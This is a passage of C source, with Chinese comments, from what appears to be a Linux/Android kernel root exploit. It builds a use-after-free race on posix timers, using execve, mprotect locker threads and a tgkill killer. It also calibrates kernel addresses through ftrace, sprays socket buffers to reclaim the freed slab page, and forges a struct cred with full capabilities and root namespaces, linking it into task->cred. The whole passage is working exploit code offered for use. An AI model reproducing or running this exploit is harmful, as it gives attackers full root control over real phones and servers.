		/* tracing_on=0 刚生效，稍等一拍再读，避免读到半提交的 per-cpu 页 */
		usleep(20000);
		free(pfns);
		pfns = NULL;
		n_pfns = calib_collect_order1_pfns(&pfns, 1);
		got = 0;
		(void)kprobe_timer_probe_collect(&sess, tid, ptrs, CALIB_TIMERS, &got);
		for (int i = 0; i < made; i++)
			(void)timer_delete(ids[i]);
		dprintf(STDOUT_FILENO,
			"[calib] kprobe round %d: timers=%d order1_pfns=%zu\n",
			round, got, n_pfns);
		if (got <= 0 && round == 0)
			continue;	/* 第一轮没读到，再来一次 */
		if (got > 0 && n_pfns)
			break;
	}

	/*
	 * 不再回退 kprobe_leak_timer_ptrs()：它内部 collect 完就 disable，
	 * buffer 已被清空，之后无论怎么扫都是 0；两轮拿不到就是真拿不到。
	 */
	if (!got || !n_pfns) {
		dprintf(STDOUT_FILENO,
			"[calib] error: insufficient samples (timers=%d pfns=%zu)\n",
			got, n_pfns);
		goto out;
	}

	pages = malloc((size_t)got * sizeof(*pages));
	if (!pages)
		goto out;
	n_pages = calib_pages_from_ptrs(ptrs, (size_t)got, pages);
	dprintf(STDOUT_FILENO, "[calib] kprobe timers=%d pages=%zu order1_pfns=%zu\n",
		got, n_pages, n_pfns);
	if (!n_pages || !n_pfns) {
		dprintf(STDOUT_FILENO,
			"[calib] error: insufficient samples (pages=%zu pfns=%zu window_records=%zu)\n",
			n_pages, n_pfns, count_page_alloc_records(NULL));
		goto out;
	}
	base = calib_solve_lmap(pages, n_pages, pfns, n_pfns, &score);
	if (!base || score < CALIB_MIN_SCORE) {
		dprintf(STDOUT_FILENO,
			"[calib] page_offset unsolved (base=%#" PRIx64 " score=%" PRIu64
			", pages=%zu, pfns=%zu, timers=%d, kprobe)\n",
			base, score, n_pages, n_pfns, got);
		base = 0;
		goto out;
	}
	dprintf(STDOUT_FILENO,
		"[calib] page_offset=%#" PRIx64 " (score=%" PRIu64
		", pages=%zu, pfns=%zu, timers=%d, kprobe)\n",
		base, score, n_pages, n_pfns, got);
out:
	write_file(TRACE "/tracing_on", "0\n");
	write_file(TRACE "/events/kmem/rss_stat/enable", "0\n");
	write_file(TRACE "/events/kmem/mm_page_alloc/enable", "0\n");
	trigger_cmd("!enable_event:kmem:mm_page_alloc\n");
	write_file(TRACE "/buffer_size_kb", "7\n");
	free(ids);
	free(pages);
	free(ptrs);
	free(pfns);
	return base;
}

static uint64_t calibrate_page_offset(void)
{
	uint8_t *buf;
	uint64_t *ptrs = NULL, *pages = NULL, *pfns = NULL;
	size_t n_ptrs = 0, n_pfns = 0, n_pages = 0, used = 0;
	uint64_t base = 0, score = 0;
	timer_t *tids;
	int made = 0, fd, cpu;

	if (KO_TIMER_ALLOC_PROBE_OFF)
		return calibrate_page_offset_kprobe();
	/*
	 * 非 kprobe 路径：trace 里按 KO_KITIMER_SLAB_ORDER 收 pfn，
	 * 页号移位与块对齐走 CALIB_PAGE_SHIFT / CALIB_SLAB_MASK（init_offsets
	 * 已按运行期几何设置），4K / 16K / 64K 页都能用，不再限定 4K/8K。
	 */

	/*
	 * timer_create、slab 分配和 page_alloc 记录必须落在同一个 per-CPU
	 * ring 里；先绑一个 CPU。绑定失败就放弃，宁可用 profile 值。
	 */
	cpu = cpu_count() - 1;
	if (cpu < 0)
		cpu = 0;
	if (pin_cpu(cpu) && (cpu = 0, pin_cpu(0)))
		return 0;

	tids = calloc(CALIB_TIMERS, sizeof(*tids));
	if (!tids)
		return 0;

	/* 以下任何一步失败都走 out: 统一恢复（含 buffer_size_kb 回 7） */
	if (write_file(TRACE "/buffer_size_kb", "65536\n"))
		dprintf(STDOUT_FILENO, "[calib] buffer_size_kb not writable\n");

	dprintf(STDOUT_FILENO, "[calib] probing page_offset on cpu%d ...\n", cpu);
	if (arm_kmem_cache_alloc())
		goto out;
	/* 与 reclaim_trace_begin() 一致：trigger + kick 才是可靠的 arm 方式 */
	trigger_cmd("enable_event:kmem:mm_page_alloc\n");
	if (trace_reset_window() || kick_rss())
		goto out;

	for (int i = 0; i < CALIB_TIMERS; i++) {
		struct sigevent ev;

		memset(&ev, 0, sizeof(ev));
		ev.sigev_notify = SIGEV_NONE;
		if (timer_create(CLOCK_MONOTONIC, &ev, &tids[i]))
			break;
		made++;
	}
	/* 等 trace 记录提交完；随后关 tracing，窗口内容就不会再被噪声挤掉 */
	usleep(20000);
	if (write_file(TRACE "/tracing_on", "0\n"))
		goto out;

	n_pfns = calib_collect_order1_pfns(&pfns, 0);

	buf = raw_buf(8U << 20);
	if (!buf || !made)
		goto out;
	{
		char path[128];

		snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
		/* 非阻塞：tracing 已关，读完即 EAGAIN，不走 SIGALRM（此时还没装 handler） */
		fd = open(path, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
		if (fd < 0)
			goto out;
		while (used + 4096 < (8U << 20)) {
			ssize_t got = read(fd, buf + used, (8U << 20) - used);

			if (got <= 0)
				break;
			used += (size_t)got;
		}
		close(fd);
	}

	/* 不按 site 过滤（site 需要 slide），只认 sizeof(struct k_itimer) */
	{
		uint64_t sizes[5] = { KITIMER_SIZE, 0x108, 0x100, 0x110, 0x118 };

		ptrs = calib_scan_kitimer(buf, used, 0, 0, 0, sizes, 5, &n_ptrs);
	}
	if (!ptrs || !n_ptrs || !n_pfns)
		goto out;
	pages = malloc(n_ptrs * sizeof(*pages));
	if (!pages)
		goto out;
	n_pages = calib_pages_from_ptrs(ptrs, n_ptrs, pages);
	base = calib_solve_lmap(pages, n_pages, pfns, n_pfns, &score);
	if (base && score >= CALIB_MIN_SCORE)
		dprintf(STDOUT_FILENO,
			"[calib] page_offset=%#" PRIx64 " (score=%" PRIu64
			", pages=%zu, pfns=%zu, timers=%d)\n",
			base, score, n_pages, n_pfns, made);
	else {
		dprintf(STDOUT_FILENO,
			"[calib] page_offset unsolved (base=%#" PRIx64
			" score=%" PRIu64 ", pages=%zu, pfns=%zu, timers=%d)\n",
			base, score, n_pages, n_pfns, made);
		base = 0;
	}

out:
	for (int i = 0; i < made; i++)
		timer_delete(tids[i]);
	free(tids);
	free(pages);
	free(ptrs);
	free(pfns);
	quiet_reclaim_trace();
	disarm_kmem_cache_alloc();
	return base;
}

static int prepare_vmas(void)
{
	long page = (long)KO_PAGE_SIZE;
	int fd = (int)syscall(SYS_memfd_create, "v", MFD_CLOEXEC);
	void *base;
	if (fd < 0 || ftruncate(fd, page))
		return -1;
	g_vmalen = (size_t)NVMA * (size_t)page;
	base = mmap(NULL, g_vmalen, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (base == MAP_FAILED)
		return -1;
	for (int i = 0; i < NVMA; i++) {
		void *at = (char *)base + (size_t)i * (size_t)page;
		if (mmap(at, (size_t)page, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != at)
			return -1;
	}
	close(fd);
	g_vmas = base;
	return 0;
}

#define HELPER_STACK (1 << 20)

static int spawn_helper(int (*fn)(void *), void *arg)
{
	void *stack = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
			   MAP_PRIVATE | MAP_ANONYMOUS | MAP_STACK, -1, 0);
	int pid;
	if (stack == MAP_FAILED)
		return -1;
	pid = clone(fn, (char *)stack + HELPER_STACK, CLONE_VM | SIGCHLD, arg);
	return pid;
}

static int locker_fn(void *arg)
{
	int prot = PROT_NONE;
	(void)arg;
	while (!atomic_load_explicit(&g_go, memory_order_acquire)) {
		if (atomic_load_explicit(&g_stop, memory_order_acquire))
			return 0;
		sched_yield();
	}
	atomic_fetch_add_explicit(&g_lockers, 1, memory_order_release);
	while (!atomic_load_explicit(&g_stop, memory_order_acquire)) {
		int rc;
		atomic_store_explicit(&g_in_mprotect, 1, memory_order_release);
		rc = mprotect(g_vmas, g_vmalen, prot);
		atomic_store_explicit(&g_in_mprotect, 0, memory_order_release);
		if (rc && atomic_exchange_explicit(&g_mprotect_reported, 1, memory_order_relaxed) == 0)
			dprintf(STDOUT_FILENO, "[locker] mprotect errno=%d\n", errno);
		prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
	}
	return 0;
}

static int killer_fn(void *arg)
{
	int tgid = (int)(intptr_t)arg;
	int old;
	/*
	 * 3 个 locker 都挤在 CPU1 做 mprotect，killer 如果继承同一个 CPU，
	 * tgkill 轮询会被饿死：等它发现 old tid 消失时，exec 已经跑完
	 * （[uaf] child code=1 status=0），或者 kill 落在 begin_new_exec 的
	 * posix_cpu_timers_exit 之后（status=9 但没有 UAF）。
	 * killer 单独放到 CPU2，de_thread 一发生就能立刻发 SIGKILL。
	 */
	(void)pin_cpu(2);
	while (!(old = atomic_load_explicit(&g_exec_tid, memory_order_acquire))) {
		if (atomic_load_explicit(&g_stop, memory_order_acquire))
			return 0;
		sched_yield();
	}
	for (;;) {
		if (syscall(SYS_tgkill, tgid, old, 0) < 0 && errno == ESRCH)
			break;
		if (atomic_load_explicit(&g_stop, memory_order_acquire))
			return 0;
	}
	syscall(SYS_tgkill, tgid, tgid, SIGKILL);
	dprintf(STDOUT_FILENO, "[killer] SIGKILL tgid=%d old=%d errno=%d\n",
		tgid, old, errno);
	return 0;
}

static void *exec_fn(void *arg)
{
	struct sigevent event;
	struct itimerspec spec;
	char *argv[] = { (char *)"uaf_plant", (char *)"--exec-ok", NULL };
	(void)arg;
	struct sigevent armed_event;
	memset(&event, 0, sizeof(event));
	event.sigev_notify = SIGEV_NONE;
	memset(&armed_event, 0, sizeof(armed_event));
	armed_event.sigev_notify = SIGEV_SIGNAL;
	armed_event.sigev_signo = SIGRTMIN;
	memset(&spec, 0, sizeof(spec));
	spec.it_value.tv_sec = 3600;
	if (pin_cpu(0))
		_exit(116);
	while (atomic_load_explicit(&ipc->phase, memory_order_acquire) < 2) {
		if (atomic_load_explicit(&g_stop, memory_order_acquire))
			_exit(124);
		sched_yield();
	}
	timer_t armed;
	int made = 0;

	/*
	 * 前 1023 个只创建、不 arm。armed 是第 1024 个分配，正好是 32 obj/slab
	 * 这一 slab 的最后一个对象：它所在 slab 在 armed 创建时已经填满，
	 * 不会被后续（或别的进程）分配插进来，退出时整页可被 SLUB 丢弃。
	 * 放最后一个会落在最新 slab，容易被 per-CPU partial 留住，收不到 mm_page_free。
	 */
	for (int i = 0; i < 1023; i++) {
		timer_t extra;
		if (timer_create(CLOCK_THREAD_CPUTIME_ID, &event, &extra))
			_exit(120);
		made++;
	}
	ipc->exec_tid = (int)syscall(SYS_gettid);
	atomic_store_explicit(&ipc->timers_ready, 1, memory_order_release);
	while (atomic_load_explicit(&ipc->timers_ready, memory_order_acquire) != 2) {
		struct timespec t = { .tv_nsec = 1000000 };
		if (atomic_load_explicit(&g_stop, memory_order_acquire))
			_exit(126);
		nanosleep(&t, NULL);
	}
	/*
	 * 这一条落在 parent 刚打开的窗口里，是窗口内唯一一条
	 * do_timer_create 的 k_itimer 分配；collect_armed() 按 pid 只会看到它。
	 */
	if (timer_create(CLOCK_THREAD_CPUTIME_ID, &armed_event, &armed))
		_exit(120);
	if (timer_settime(armed, 0, &spec, NULL))
		_exit(120);
	made++;
	atomic_store_explicit(&ipc->timers_ready, 3, memory_order_release);
	while (atomic_load_explicit(&ipc->timers_ready, memory_order_acquire) != 4) {
		struct timespec t = { .tv_nsec = 1000000 };
		if (atomic_load_explicit(&g_stop, memory_order_acquire))
			_exit(127);
		nanosleep(&t, NULL);
	}
	/* 剩下的 1024 个在采集之后补齐，它们的记录不会再进 armed 的窗口 */
	for (int i = 0; i < 1024; i++) {
		timer_t extra;
		if (timer_create(CLOCK_THREAD_CPUTIME_ID, &event, &extra))
			_exit(120);
		made++;
	}
	if (made < 2048)
		_exit(120);
	atomic_store_explicit(&g_exec_tid, (int)syscall(SYS_gettid), memory_order_release);
	atomic_store_explicit(&ipc->phase, 3, memory_order_release);
	while (atomic_load_explicit(&ipc->phase, memory_order_acquire) < 4) {
		if (atomic_load_explicit(&g_stop, memory_order_acquire))
			_exit(125);
		sched_yield();
	}
	atomic_store_explicit(&g_go, 1, memory_order_release);
	while (atomic_load_explicit(&g_in_mprotect, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&g_stop, memory_order_acquire))
			_exit(123);
		sched_yield();
	}
	dprintf(STDOUT_FILENO, "[exec_body] begin tid=%ld\n", (long)syscall(SYS_gettid));
	execve("/proc/self/exe", argv, NULL);
	_exit(122);
}

static int child_race(void)
{
	pthread_t exec_thread;
	sigset_t block;
	int tgid = (int)getpid();
	sigemptyset(&block);
	sigaddset(&block, SIGRTMIN);
	sigprocmask(SIG_BLOCK, &block, NULL);
	if (prepare_vmas())
		_exit(110);
	dprintf(STDOUT_FILENO, "[race_child] vmas ready pid=%d\n", getpid());
	if (pin_cpu(1))
		_exit(115);
	for (int i = 0; i < 3; i++) {
		int pid = spawn_helper(locker_fn, NULL);
		if (pid < 0)
			_exit(111);
		ipc->helpers[ipc->nhelpers++] = pid;
	}
	{
		int pid = spawn_helper(killer_fn, (void *)(intptr_t)tgid);
		if (pid < 0)
			_exit(112);
		ipc->helpers[ipc->nhelpers++] = pid;
	}
	if (pthread_create(&exec_thread, NULL, exec_fn, NULL))
		_exit(114);
	atomic_store_explicit(&ipc->phase, 1, memory_order_release);
	for (;;)
		pause();
}

static int wait_phase(int want)
{
	for (int i = 0; i < 600; i++) {
		struct timespec pause = { .tv_nsec = 50000000 };
		if (atomic_load_explicit(&ipc->phase, memory_order_acquire) >= want)
			return 0;
		nanosleep(&pause, NULL);
	}
	return -1;
}

/* timers_ready 是精确值握手，不能用 >=（5/6 之类的旧 phase 不能顶替）。 */
static int wait_timers_ready(int want)
{
	for (int i = 0; i < 2000; i++) {
		struct timespec pause = { .tv_nsec = 1000000 };
		if (atomic_load_explicit(&ipc->timers_ready, memory_order_acquire) == want)
			return 0;
		nanosleep(&pause, NULL);
	}
	return -1;
}

static void stop_helpers(void)
{
	if (!ipc)
		return;
	for (int i = 0; i < ipc->nhelpers && i < 4; i++) {
		if (ipc->helpers[i] > 0)
			kill(ipc->helpers[i], SIGKILL);
	}
}
static int wait_zombie(pid_t child, int *status_out)
{
	for (int i = 0; i < 400; i++) {
		siginfo_t info;
		struct timespec pause = { .tv_nsec = 50000000 };
		memset(&info, 0, sizeof(info));
		if (waitid(P_PID, (id_t)child, &info, WEXITED | WNOHANG | WNOWAIT))
			return -1;
		if (info.si_pid == child) {
			*status_out = info.si_status;
			return info.si_code;
		}
		nanosleep(&pause, NULL);
	}
	return 0;
}

#define MAX_CPU 16
#define PER_CPU_RINGS 512
static uint64_t g_cpu_ctx[MAX_CPU][PER_CPU_RINGS];
static int g_cpu_n[MAX_CPU];

static void destroy_rings(void)
{
	for (int cpu = 0; cpu < MAX_CPU; cpu++) {
		for (int i = 0; i < g_cpu_n[cpu]; i++)
			syscall(SYS_io_destroy, g_cpu_ctx[cpu][i]);
		g_cpu_n[cpu] = 0;
	}
	g_nrings = 0;
}

static unsigned long *g_hold;
static int g_nhold;

static void free_aio_hold(void)
{
	for (int i = 0; i < g_nhold; i++)
		syscall(SYS_io_destroy, g_hold[i]);
	g_nhold = 0;
	free(g_hold);
	g_hold = NULL;
}
#define STREAM_PAIRS 64
static int g_stream[STREAM_PAIRS][2];
static int g_nstream;
static unsigned g_shift;
static uint64_t g_task;
static uint64_t g_cred_kva;
static int g_plant_cred;

static int g_wake[2] = { -1, -1 };
static int g_report[2] = { -1, -1 };
static pid_t g_cred_child_pid = -1;

static void close_stream(void)
{
	for (int i = 0; i < g_nstream; i++) {
		if (g_stream[i][0] >= 0)
			close(g_stream[i][0]);
		if (g_stream[i][1] >= 0)
			close(g_stream[i][1]);
		g_stream[i][0] = g_stream[i][1] = -1;
	}
	g_nstream = 0;
}

/*
 * Forged-cred field offsets are profile-driven (blob v4, see the statics at
 * the top of this file and init_offsets()). That closes review item B4: a KMI
 * shift now only means regenerating the profile from the device's boot.img
 * (BTF gives the real struct cred layout), no C change is needed.
 */

/*
 * R1：从 reclaim_stream 抽出的「构造 8KB 灌入模式」。
 *
 * 两种形态（由 g_plant_cred 决定）：
 *   g_plant_cred=1  摆一份伪造 cred，字段偏移用 CRED_OFF_*（见 B4）：
 *                     cred 在 node_off + CVE98260_CRED_NODE_DELTA，
 *                     node 自身写成自洽 rb_node，两者不重叠。
 *   g_plant_cred=0  以 24 字节步长铺 k_itimer 的 rb_node，让悬挂节点指向 target。
 * 返回 0 成功；-1 表示该页布局放不下（已打印原因）。
 */
static int build_stream_pattern(unsigned char *pat, unsigned node_off,
				uint64_t base, uint64_t target, uint64_t victim)
{
	if (g_plant_cred) {
		uint64_t page = g_page_offset + (base << KO_PAGE_SHIFT);
		uint64_t node_kva = victim + KITIMER_NODE;
		/*
		 * 5.15/6.1：struct cred 的 usage 只有 4 字节（uid@4）。cred 若压在
		 * timerqueue_node 上，node->__rb_parent_color 的高 32 位会被 memset 成 0，
		 * 得到 0x00000000<low32(node_kva)> —— 一个未映射的用户地址。
		 * rb_erase()/rb_next() 取 parent 时解它 -> Oops -> panic_on_oops，
		 * 现象就是 [stream_backfill] page_freed=1 之后设备立刻死机。
		 * 而且这条路径从来不会写 rb_left，也就永远装不上 cred。
		 *
		 * 改成把 cred 挪到 node 之后 CVE98260_CRED_NODE_DELTA，两者不重叠：
		 *   node[0x00] = cred 地址（可解、且 != node，能过 RB_EMPTY_NODE 检查）
		 *   node[0x08] = NULL            -> __rb_right
		 *   node[0x10] = &task->cred     -> __rb_left，rb_erase 的
		 *                                   tmp->__rb_parent_color = pc
		 *                                   正是把 pc(=cred 地址) 写进 task->cred
		 *
		 * 但真正决定生死的是收尾：页被回收之后，最后一个线程被 waitpid()
		 * 回收时 __exit_signal(group_dead) -> posix_cpu_timers_exit_group()
		 * 会跑一个
		 *     while (rb_leftmost) { timerqueue_del(head, node);
		 *                           node->base = 0; }
		 * 循环，而 timerqueue_del 里 rb_leftmost = rb_next(node)。
		 * rb_next 只在 parent 链走空时返回 NULL，所以必须让这趟攀爬在
		 * cred 这里收尾：
		 *   rb_next(node): parent = cred(=node->__rb_parent_color)
		 *                  node == cred->rb_right ? -> node = cred
		 *                  rb_parent(cred) == NULL  -> 返回 NULL
		 * 即：
		 *   cred+0x00 (usage) <= 3        -> rb_parent(cred) = usage & ~3 = 0
		 *   cred+0x08                     = node 地址 -> 让攀爬走到 cred
		 * 少了这一步，rb_leftmost 会变成 cred 地址，下一轮把 cred 当 rb_node 用，
		 * 还会把 pc 写进 &task->cred（变成 2），当场 panic。
		 * cred+0x08 里那个 node 地址随后由 __rb_change_child 覆盖成 &task->cred，
		 * 再由 one_uaf(g_cred_kva + 8) 的零写清成 gid/suid = 0（见 uaf_plant_main）。
		 */
		unsigned cred_off = node_off + CVE98260_CRED_NODE_DELTA;
		uint64_t cred_kva = node_kva + CVE98260_CRED_NODE_DELTA;
		unsigned blob = cred_off >= 0x40 ? 0 : KO_SLAB_SIZE - 0x100u;
		uint64_t *cred;
		if (cred_off + CRED_PLANT_SIZE > KO_SLAB_SIZE ||
		    blob + 32 > KO_SLAB_SIZE ||
		    page + node_off != node_kva) {
			dprintf(STDOUT_FILENO, "[cred] plant does not fit off=%#x\n",
				cred_off);
			return -1;
		}
		if (!(cred_off >= blob + 32 || blob >= cred_off + CRED_PLANT_SIZE)) {
			dprintf(STDOUT_FILENO, "[cred] blob overlaps node\n");
			return -1;
		}
		*(uint64_t *)(pat + node_off)      = cred_kva;
		*(uint64_t *)(pat + node_off + 8)  = 0;
		*(uint64_t *)(pat + node_off + 16) = g_task + TASK_CRED;

		cred = (uint64_t *)(pat + cred_off);
		/*
		 * cred[0] = usage：必须非 0（防止提前被释放），且 <= 3，
		 *            这样 rb_parent(cred) = usage & ~3 == 0，rb_next 才能收尾。
		 * cred[1] = node 地址：rb_next(node) 沿 parent 爬到 cred 时，
		 *            靠 cred->rb_right == node 才继续往上走并返回 NULL。
		 */
		cred[0] = 2;
		cred[1] = node_kva;
		*(uint64_t *)((char *)cred + CRED_OFF_CAP_INH)  = FULLCAP;
		*(uint64_t *)((char *)cred + CRED_OFF_CAP_PERM) = FULLCAP;
		*(uint64_t *)((char *)cred + CRED_OFF_CAP_EFF)  = FULLCAP;
		*(uint64_t *)((char *)cred + CRED_OFF_CAP_BSET) = FULLCAP;
		*(uint64_t *)((char *)cred + CRED_OFF_CAP_AMB)  = FULLCAP;
		*(uint64_t *)((char *)cred + CRED_OFF_SELINUX)  = page + blob;
		*(uint64_t *)((char *)cred + CRED_OFF_ROOT_USER)= slide_addr(LINK_ROOT_USER);
		*(uint64_t *)((char *)cred + CRED_OFF_USER_NS)  = slide_addr(LINK_USER_NS);
		*(uint64_t *)((char *)cred + CRED_OFF_UCOUNTS)  = slide_addr(LINK_UCOUNTS);
		*(uint64_t *)((char *)cred + CRED_OFF_GROUPS)   = slide_addr(LINK_GROUPS);
		dprintf(STDOUT_FILENO,
			"[cred] node=%#" PRIx64 " cred=%#" PRIx64
			" task+cred=%#" PRIx64 " off=%#x\n",
			node_kva, cred_kva, g_task + TASK_CRED, node_off);
	} else {
		unsigned align = node_off % 24u;
		for (unsigned off = align; off + 24 <= KO_SLAB_SIZE; off += 24) {
			uint64_t *node = (uint64_t *)(pat + off);
			node[0] = 0;
			node[1] = 0;
			node[2] = target;
		}
		dprintf(STDOUT_FILENO, "[stream_backfill] tile align=%u off=%#x\n", align, node_off);
	}
	return 0;
}

/** R1：从 reclaim_stream 抽出的「开 STREAM_PAIRS 对已放大缓冲的 socketpair」。 */
static int open_stream_pairs(int big)
{
	g_nstream = 0;
	for (int i = 0; i < STREAM_PAIRS; i++) {
		if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_stream[i]))
			break;
		setsockopt(g_stream[i][0], SOL_SOCKET, SO_SNDBUF, &big, sizeof(big));
		setsockopt(g_stream[i][1], SOL_SOCKET, SO_RCVBUF, &big, sizeof(big));
		fcntl(g_stream[i][0], F_SETFL, O_NONBLOCK);
		g_nstream++;
	}
	return g_nstream ? 0 : -1;
}

/*
 * 喷涂参数。几何不同，策略不同（见 spray_geom()）：
 *
 *   SKROOT_GEOM     auto（默认）| legacy | bucket
 *                   legacy = 4K/8K 老内核：写 8192，任意 alloc 算命中
 *                   bucket = 16K/64K 页：按 slabinfo 挑桶 + order 校验
 *   SKROOT_WLEN     写进 socket 的字节数（+SKB_SHINFO 才是 skb head 的桶）
 *   SKROOT_ROUNDS   轮数
 *   SKROOT_SENDS    每轮 write 次数
 *   SKROOT_BUDGET   喷涂常驻内核内存上限（字节，默认 80MB）
 */
static size_t env_ul(const char *name, size_t dflt)
{
	const char *s = getenv(name);
	char *end;
	unsigned long v;

	if (!s || !*s)
		return dflt;
	errno = 0;
	v = strtoul(s, &end, 0);
	if (errno || *end || v == 0)
		return dflt;
	return (size_t)v;
}

/*
 * 读 /proc/slabinfo 里某个 cache 的 (对象大小, 每 slab 页数)。
 * 列序：name active num_objs objsize objperslab pagesperslab ...
 */
static int slabinfo_lookup(const char *name, size_t *objsz, size_t *pages)
{
	FILE *f = fopen("/proc/slabinfo", "r");
	char line[256], nm[64];
	unsigned long act, tot, osz, objs, pgs;

	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		if (sscanf(line, "%63s %lu %lu %lu %lu %lu", nm, &act, &tot,
			   &osz, &objs, &pgs) != 6)
			continue;
		if (strcmp(nm, name) != 0)
			continue;
		fclose(f);
		if (!osz || !pgs || pgs > 1024 || (pgs & (pgs - 1)))
			return -1;
		*objsz = osz;
		*pages = pgs;
		return 0;
	}
	fclose(f);
	return -1;
}

struct spray_pick {
	char name[28];
	size_t objsz;	/* 桶对象大小 */
	size_t pages;	/* pagesperslab */
	size_t slab;	/* pages << KO_PAGE_SHIFT */
	unsigned objs;	/* slab 内对象数 */
	unsigned order;	/* log2(pages)：这个桶建新 slab 时 buddy 给的 order */
};

/*
 * 命中要同时满足两件事，概率是两者相乘：
 *   1) 拿到的对象起点正好是 victim 页基址 —— 共享 1/objs；
 *   2) 合并出来的大块正好以 base 开头 —— slab 越大越难对齐，1/(slab/块大小)。
 * 第二项里 slab 越大越差、对象越大越好，约掉常数后只剩 objsz / slab²。
 * 用交叉相乘比较，避免浮点。
 */
static int pick_better(const struct spray_pick *a, const struct spray_pick *b)
{
	unsigned long long l = (unsigned long long)a->objsz * b->slab * b->slab;
	unsigned long long r = (unsigned long long)b->objsz * a->slab * a->slab;

	return l > r;
}

/*
 * 按实测 slab order 选桶：对象必须 >= victim 块（对象起点正好落在 base 时，
 * 一次 write 才能覆盖整块）。候选只取 KO_SLAB_SIZE / 2×KO_SLAB_SIZE 两档：
 * 再大的桶理论份额更高，但每笔 write 常驻的内核内存也翻倍，手机上是 OOM 风险。
 * 返回 0 表示挑到了，-1 表示 /proc/slabinfo 读不到。
 */
static int pick_spray_bucket(struct spray_pick *best)
{
	static const char *pfx[] = { "kmalloc-", "kmalloc-cg-", "kmalloc-rcl-" };
	size_t want[2];
	int found = 0;

	memset(best, 0, sizeof(*best));
	want[0] = KO_SLAB_SIZE;
	want[1] = KO_SLAB_SIZE * 2u;
	/*
	 * want[1] 在 4K 页内核上永远查不到：KMALLOC_MAX_CACHE_SIZE = 8K，
	 * 16384 的请求直接走 kmalloc_large -> alloc_pages(order=2)，不会创建
	 * 16K 的 slab cache，所以 /proc/slabinfo 里没有这行（设备上
	 * `grep -iE 'kmalloc.*16k' /proc/slabinfo` 无输出即是此因，不是权限）。
	 * 保留这轮查询只是为了 16K 页内核（那里 16K 才是最大 cache）。
	 */
	for (int w = 0; w < 2; w++) {
		for (int p = 0; p < 3; p++) {
			struct spray_pick c;
			char name[64];
			size_t objsz, pages;

			snprintf(name, sizeof(name), "%s%uk", pfx[p],
				 (unsigned)(want[w] >> 10));
			if (slabinfo_lookup(name, &objsz, &pages))
				continue;
			if (objsz < KO_SLAB_SIZE || pages < KO_SLAB_PFNS)
				continue;
			memset(&c, 0, sizeof(c));
			snprintf(c.name, sizeof(c.name), "%s", name);
			c.objsz = objsz;
			c.pages = pages;
			c.slab = pages << KO_PAGE_SHIFT;
			if (!objsz || c.slab % KO_SLAB_SIZE)
				continue;
			c.objs = (unsigned)(c.slab / objsz);
			if (!c.objs)
				continue;
			c.order = 0;
			while ((size_t)(1u << c.order) < pages)
				c.order++;
			dprintf(STDOUT_FILENO,
				"[spray] cand %s obj=%zu slab=%zu pages=%zu order=%u objs=%u score=1/%u\n",
				c.name, c.objsz, c.slab, c.pages, c.order, c.objs,
				c.objs * (unsigned)(c.slab / KO_SLAB_SIZE));
			if (!found || pick_better(&c, best)) {
				*best = c;
				found = 1;
			}
		}
	}
	return found ? 0 : -1;
}

/*
 * GEOM_BUCKET 下的命中校验：order 必须等于我们自己那发分配该有的 order。
 * GEOM_LEGACY 不走这里（老版语义：任何 pfn==base 的 alloc 都算命中）。
 */
static int trace_hit(const struct trace_match *m, unsigned spray_order,
		     int order_known)
{
	if (m->kma_seen)
		return 1;
	if (!m->alloc_seen)
		return 0;
	if (order_known && m->alloc_order >= 0 &&
	    (uint32_t)m->alloc_order != spray_order) {
		dprintf(STDOUT_FILENO,
			"[stream_backfill] stale alloc order=%d != spray order=%u, keep spraying\n",
			m->alloc_order, spray_order);
		return 0;
	}
	return 1;
}

static int reclaim_stream(uint64_t victim, uint64_t target)
{
	uint64_t base = object_pfn(victim + KITIMER_NODE) &
			~(uint64_t)(KO_SLAB_PFNS - 1u);
	unsigned node_off = (unsigned)((victim + KITIMER_NODE) & KO_SLAB_MASK);
	unsigned char *pat;
	/*
	 * 4K 页 / 8K 块的几何上，喷涂长度必须和 uaf_plant这个可以.c 一致：
	 * write KO_SLAB_SIZE（8192）。那一版两处 write() 都是这个长度，注释也
	 * 写明 KO_SLAB_SIZE 就是 skb head 的 kmalloc 桶尺寸，可用线性区是
	 * KO_SLAB_SIZE - SKB_SHINFO。
	 *
	 * 不要按日志去改这个值：之前改成 7808（想让 8192+shinfo 落回 8K 桶），
	 * 日志来源不可靠，已撤回。真要试，用 SKROOT_WLEN=7808，别动默认值。
	 */
	struct spray_pick pick;
	size_t wlen, dflt, patsz, budget, skb_head, lin_end, alloc_sz;
	int use_legacy = (spray_geom() == GEOM_LEGACY);
	unsigned spray_order = 0;	/* GEOM_BUCKET：我们自己那发分配的 page order */
	int order_known = 0;		/* spray_order 是否可信（0 也是合法 order） */
	int picked = 0;			/* pick_spray_bucket 是否选中了桶 */
	int rounds, sends;
	int big = 16 << 20, hit = 0, writes = 0, post_writes = 0;
	struct trace_match m;
	struct timespec start, now;
	cpu_set_t saved_aff;
	int have_aff, pinned = 0;

	have_aff = sched_getaffinity(0, sizeof(saved_aff), &saved_aff) == 0;

	/*
	 * 4K/8K 直接写 KO_SLAB_SIZE，与 uaf_plant这个可以.c 一致。
	 * 只有其它几何才去读 slabinfo 挑桶。
	 */
	if (use_legacy) {
		/*
		 * 与 uaf_plant这个可以.c 逐字一致：两处 write() 都写 KO_SLAB_SIZE，
		 * 并把 KO_SLAB_SIZE 当作 skb head 的 kmalloc 桶尺寸；那一版的注释
		 * 也确认线性区上界是 KO_SLAB_SIZE - SKB_SHINFO。
		 *
		 * 曾按日志改成 7808，日志不可靠已撤回。若某个机型上 8192 把
		 * __alloc_skb(+shinfo) 顶到 16K 桶，用 SKROOT_WLEN=7808 手动退，
		 * 不改默认值。
		 */
		dflt = KO_SLAB_SIZE;
		dprintf(STDOUT_FILENO, "[spray] geom=legacy(4K/8K) wlen=%zu\n",
			dflt);
	} else if (pick_spray_bucket(&pick) == 0) {
		picked = 1;
		dflt = pick.objsz > SKB_SHINFO ? pick.objsz - SKB_SHINFO : 0;
		dprintf(STDOUT_FILENO,
